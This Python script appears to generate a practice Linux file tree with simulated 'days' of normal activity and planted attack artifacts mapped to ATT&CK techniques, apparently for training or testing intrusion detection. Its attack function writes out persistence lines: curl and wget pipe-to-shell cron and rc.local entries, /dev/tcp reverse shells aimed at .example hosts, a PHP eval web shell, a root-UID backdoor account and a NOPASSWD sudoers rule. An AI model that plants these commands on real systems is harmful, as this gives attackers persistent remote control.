"""A practice Linux machine as a folder tree, plus 'days' of changes: normal work, and attacks from 18 ATT&CK techniques.
Everything is made up and harmless: 'programs' are random bytes with an ELF header, the attacker's commands are text
that points at .example addresses, and the 'ransomware' is a XOR with random bytes done by this script."""
import gzip
import os
import random
import string

WORDS = ("report budget meeting notes plan draft invoice school project physics chemistry essay summary trip photos list "
         "minutes agenda review proposal letter science maths history club results timetable research").split()


def w(path, data, mode=0o644):
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "wb" if isinstance(data, bytes) else "w") as fh:
        fh.write(data)
    os.chmod(path, mode)


def append(path, text):
    with open(path, "a") as fh:
        fh.write(text)


def prose(rng, n):
    return " ".join(rng.choice(WORDS) for _ in range(n)).capitalize() + ".\n"


def elf(rng, n=None):
    return b"\x7fELF\x02\x01\x01\x00" + rng.randbytes(n or rng.randint(2000, 20000))


def jpeg(rng):
    return b"\xff\xd8\xff\xe0" + rng.randbytes(rng.randint(3000, 9000))


def build(root, seed=0):
    rng = random.Random(seed)
    j = lambda *p: os.path.join(root, *p)
    users = ["alice", "bob"]
    w(j("etc/passwd"), "root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n"
      "www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\nsshd:x:110:65534::/run/sshd:/usr/sbin/nologin\n"
      + "".join(f"{u}:x:{1000 + i}:{1000 + i}:{u.title()}:/home/{u}:/bin/bash\n" for i, u in enumerate(users)))
    w(j("etc/group"), "root:x:0:\nsudo:x:27:alice\nwww-data:x:33:\n")
    w(j("etc/shadow"), "".join(f"{u}:$6$fake$fakehash:19000:0:99999:7:::\n" for u in ["root"] + users), 0o640)
    w(j("etc/sudoers"), "Defaults env_reset\nroot ALL=(ALL:ALL) ALL\n%sudo ALL=(ALL:ALL) ALL\n", 0o440)
    w(j("etc/crontab"), "SHELL=/bin/sh\n17 * * * * root cd / && run-parts --report /etc/cron.hourly\n")
    w(j("etc/cron.daily/logrotate"), "#!/bin/sh\n/usr/sbin/logrotate /etc/logrotate.conf\n", 0o755)
    w(j("etc/profile"), 'if [ -d /etc/profile.d ]; then for i in /etc/profile.d/*.sh; do . $i; done; fi\n')
    w(j("etc/bash.bashrc"), "PS1='\\u@\\h:\\w\\$ '\n")
    w(j("etc/hosts"), "127.0.0.1 localhost\n")
    w(j("etc/ssh/sshd_config"), "PermitRootLogin no\nPasswordAuthentication no\n")
    w(j("etc/pam.d/sshd"), "@include common-auth\n")
    w(j("lib/systemd/system/ssh.service"), "[Service]\nExecStart=/usr/sbin/sshd -D\n")
    w(j("etc/systemd/system/multi-user.target.wants/ssh.service"), "[Service]\nExecStart=/usr/sbin/sshd -D\n")
    w(j("lib/x86_64-linux-gnu/security/pam_unix.so"), elf(rng))
    w(j("var/lib/dpkg/status"), "Package: bash\nVersion: 5.2\n" * 50)
    for b in ["ls", "cat", "cp", "mv", "bash", "sh", "grep", "sed", "tar", "gzip", "ps", "ssh", "curl", "python3", "vim",
              "find", "awk", "less", "top", "kill", "chmod", "id", "whoami", "env", "date", "du", "df", "rm", "mkdir", "ln"]:
        w(j("usr/bin", b), elf(rng), 0o755)
    for b in ["sudo", "passwd", "su", "mount"]:
        w(j("usr/bin", b), elf(rng), 0o4755)
    for b in ["sshd", "cron", "logrotate", "useradd"]:
        w(j("usr/sbin", b), elf(rng), 0o755)
    w(j("var/www/html/index.php"), "<?php echo 'Welcome to the school club site'; ?>\n")
    w(j("var/www/html/contact.php"), "<?php $name = htmlspecialchars($_POST['name'] ?? ''); echo \"Thanks $name\"; ?>\n")
    w(j("var/www/html/style.css"), "body{font-family:sans-serif}\n")
    for log in ["syslog", "auth.log", "nginx/access.log"]:
        w(j("var/log", log), "".join(f"Dec 11 0{rng.randint(0, 9)}:00:00 host svc: {rng.choice(WORDS)} ok\n" for _ in range(rng.randint(200, 600))))
    for i, u in enumerate(users):
        w(j("home", u, ".bashrc"), "alias ll='ls -l'\nexport EDITOR=vim\n")
        w(j("home", u, ".profile"), ". ~/.bashrc\n")
        w(j("home", u, ".ssh/authorized_keys"), f"ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAA{''.join(rng.choice(string.ascii_letters) for _ in range(43))} {u}@laptop\n", 0o600)
        for k in range(rng.randint(60, 120)):
            w(j("home", u, "Documents", f"{rng.choice(WORDS)}-{k}.txt"), "".join(prose(rng, rng.randint(8, 30)) for _ in range(rng.randint(5, 60))))
        for k in range(rng.randint(10, 30)):
            w(j("home", u, "Pictures", f"IMG_{k:04d}.jpg"), jpeg(rng))
    os.makedirs(j("tmp"), exist_ok=True)
    w(j("tmp/session.lock"), "1\n")


# ---------- normal days ----------

def normal_day(root, rng):
    j = lambda *p: os.path.join(root, *p)
    did = []
    for log in ["syslog", "auth.log", "nginx/access.log"]:
        append(j("var/log", log), "".join(f"Dec 12 10:00:00 host svc: {rng.choice(WORDS)} ok\n" for _ in range(rng.randint(10, 300))))
    if rng.random() < 0.4:   # log rotation, as logrotate does it
        log = j("var/log/syslog")
        if os.path.exists(log + ".1"):
            with open(log + ".1", "rb") as fh:
                w(log + ".2.gz", gzip.compress(fh.read()))
        os.replace(log, log + ".1")
        w(log, "Dec 12 00:00:01 host rsyslogd: rotated\n")
        did.append("log rotation")
    docs = [os.path.join(d, f) for d, _, fs in os.walk(j("home")) for f in fs if f.endswith(".txt")]
    for p in rng.sample(docs, min(len(docs), rng.randint(1, 15))):
        append(p, prose(rng, rng.randint(5, 20)))
    for k in range(rng.randint(0, 8)):
        w(j("home/alice/Documents", f"new-{rng.choice(WORDS)}-{rng.randint(0, 99999)}.txt"), prose(rng, 40))
    for k in range(rng.randint(0, 6)):
        w(j("home/bob/Pictures", f"IMG_{rng.randint(5000, 9999)}.jpg"), jpeg(rng))
    if rng.random() < 0.35:   # package update
        bins = [f for f in os.listdir(j("usr/bin")) if not os.stat(j("usr/bin", f)).st_mode & 0o4000]
        for b in rng.sample(bins, rng.randint(3, 15)):
            w(j("usr/bin", b), elf(rng), 0o755)
        append(j("var/lib/dpkg/status"), f"Package: lib{rng.choice(WORDS)}\nVersion: 1.{rng.randint(0, 9)}\n")
        if rng.random() < 0.3:
            w(j("lib/systemd/system", f"{rng.choice(WORDS)}d.service"), "[Service]\nExecStart=/usr/sbin/cron -f\n")
        did.append("package update")
    if rng.random() < 0.3:   # a backup archive of documents (high randomness, but a real gzip file)
        w(j("home/alice", f"backup-{rng.randint(1, 99)}.tar.gz"), gzip.compress(rng.randbytes(20000)))
        did.append("backup archive")
    if rng.random() < 0.25:   # site update
        w(j("var/www/html/index.php"), f"<?php echo 'Welcome, term {rng.randint(1, 4)} news is up'; ?>\n")
        did.append("site update")
    if rng.random() < 0.2:   # a program downloaded to the home folder, not a temp folder
        w(j("home/bob/Downloads/tool"), elf(rng), 0o755)
    if rng.random() < 0.2:   # one file encrypted on purpose by its owner
        w(j("home/bob/Documents/diary.txt.gpg"), rng.randbytes(5000))
    return did


# ---------- attacks (one per day) ----------

def _xor(data, rng):
    key = rng.randbytes(len(data))
    return bytes(a ^ b for a, b in zip(data, key))


def attack(root, name, rng):
    j = lambda *p: os.path.join(root, *p)
    c2 = f"{rng.choice(WORDS)}-{rng.randint(10, 99)}.example"
    if name == "cron":
        w(j("etc/cron.d", rng.choice(["sysupdate", "apt-compat", "php-clean"])), f"*/5 * * * * root curl -fsSL http://{c2}/u.sh | sh\n")
    elif name == "user-cron":
        w(j("var/spool/cron/crontabs/alice"), f"@reboot bash -i >& /dev/tcp/{c2}/443 0>&1\n", 0o600)
    elif name == "systemd":
        w(j("etc/systemd/system", rng.choice(["dbus-update.service", "kworkerd.service"])), "[Service]\nExecStart=/tmp/.x/kw\nRestart=always\n")
    elif name == "timer":
        w(j("etc/systemd/system/cleanup.timer"), "[Timer]\nOnCalendar=hourly\n[Install]\nWantedBy=timers.target\n")
    elif name == "ssh-key":
        append(j("home", rng.choice(["alice", "bob"]), ".ssh/authorized_keys"),
               "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQ" + "".join(rng.choice(string.ascii_letters) for _ in range(60)) + " op@box\n")
    elif name == "bashrc":
        append(j("home/bob/.bashrc"), f"(nohup bash -c 'exec 3<>/dev/tcp/{c2}/8080' >/dev/null 2>&1 &)\n")
    elif name == "preload":
        w(j("etc/ld.so.preload"), "/usr/local/lib/libsys.so\n")
        w(j("usr/local/lib/libsys.so"), elf(rng))
    elif name == "account":
        append(j("etc/passwd"), "sysadm:x:0:0::/root:/bin/bash\n")
    elif name == "sudoers":
        w(j("etc/sudoers.d/90-cloud"), "bob ALL=(ALL) NOPASSWD: ALL\n", 0o440)
    elif name == "webshell":
        w(j("var/www/html/uploads", rng.choice(["img.php", "thumb.php", "x.php"])), "<?php @eval($_POST['c']); ?>\n")
    elif name == "setuid":
        w(j("tmp/.sh"), elf(rng), 0o4755)
    elif name == "dropper":
        w(j("dev/shm/.k"), elf(rng), 0o755)
    elif name == "log-wipe":
        w(j("var/log/auth.log"), "")
    elif name == "binary":
        w(j("usr/bin", rng.choice(["ls", "ps", "ssh"])), elf(rng), 0o755)
    elif name == "ransomware":
        docs = [os.path.join(d, f) for d, _, fs in os.walk(j("home")) for f in fs if f.endswith(".txt")]
        for p in rng.sample(docs, int(len(docs) * rng.uniform(0.3, 0.9))):
            with open(p, "rb") as fh:
                data = fh.read()
            os.remove(p)
            w(p + ".locked", _xor(data, rng))
        for u in ["alice", "bob"]:
            w(j("home", u, "Documents", "HOW_TO_RESTORE_FILES.txt"), "Your files are encrypted. This is a practice note.\n")
    elif name == "udev":
        w(j("etc/udev/rules.d/75-net.rules"), 'ACTION=="add", RUN+="/bin/sh -c \'/dev/shm/.k\'"\n')
    elif name == "autostart":
        w(j("home/alice/.config/autostart/updater.desktop"), "[Desktop Entry]\nExec=/home/alice/.cache/upd\n")
    elif name == "pam":
        w(j("lib/x86_64-linux-gnu/security/pam_unix.so"), elf(rng))
    elif name == "rc-local":
        w(j("etc/rc.local"), f"#!/bin/sh\nwget -qO- http://{c2}/a | sh\nexit 0\n", 0o755)
    else:
        raise ValueError(name)


ATTACKS = {
    "cron": "T1053.003", "user-cron": "T1053.003", "systemd": "T1543.002", "timer": "T1053.006", "ssh-key": "T1098.004",
    "bashrc": "T1546.004", "preload": "T1574.006", "account": "T1136.001", "sudoers": "T1548.003", "webshell": "T1505.003",
    "setuid": "T1548.001", "dropper": "T1105", "log-wipe": "T1070.002", "binary": "T1554", "ransomware": "T1486",
    "udev": "T1546.017", "autostart": "T1547.013", "pam": "T1556.003", "rc-local": "T1037.004",
}
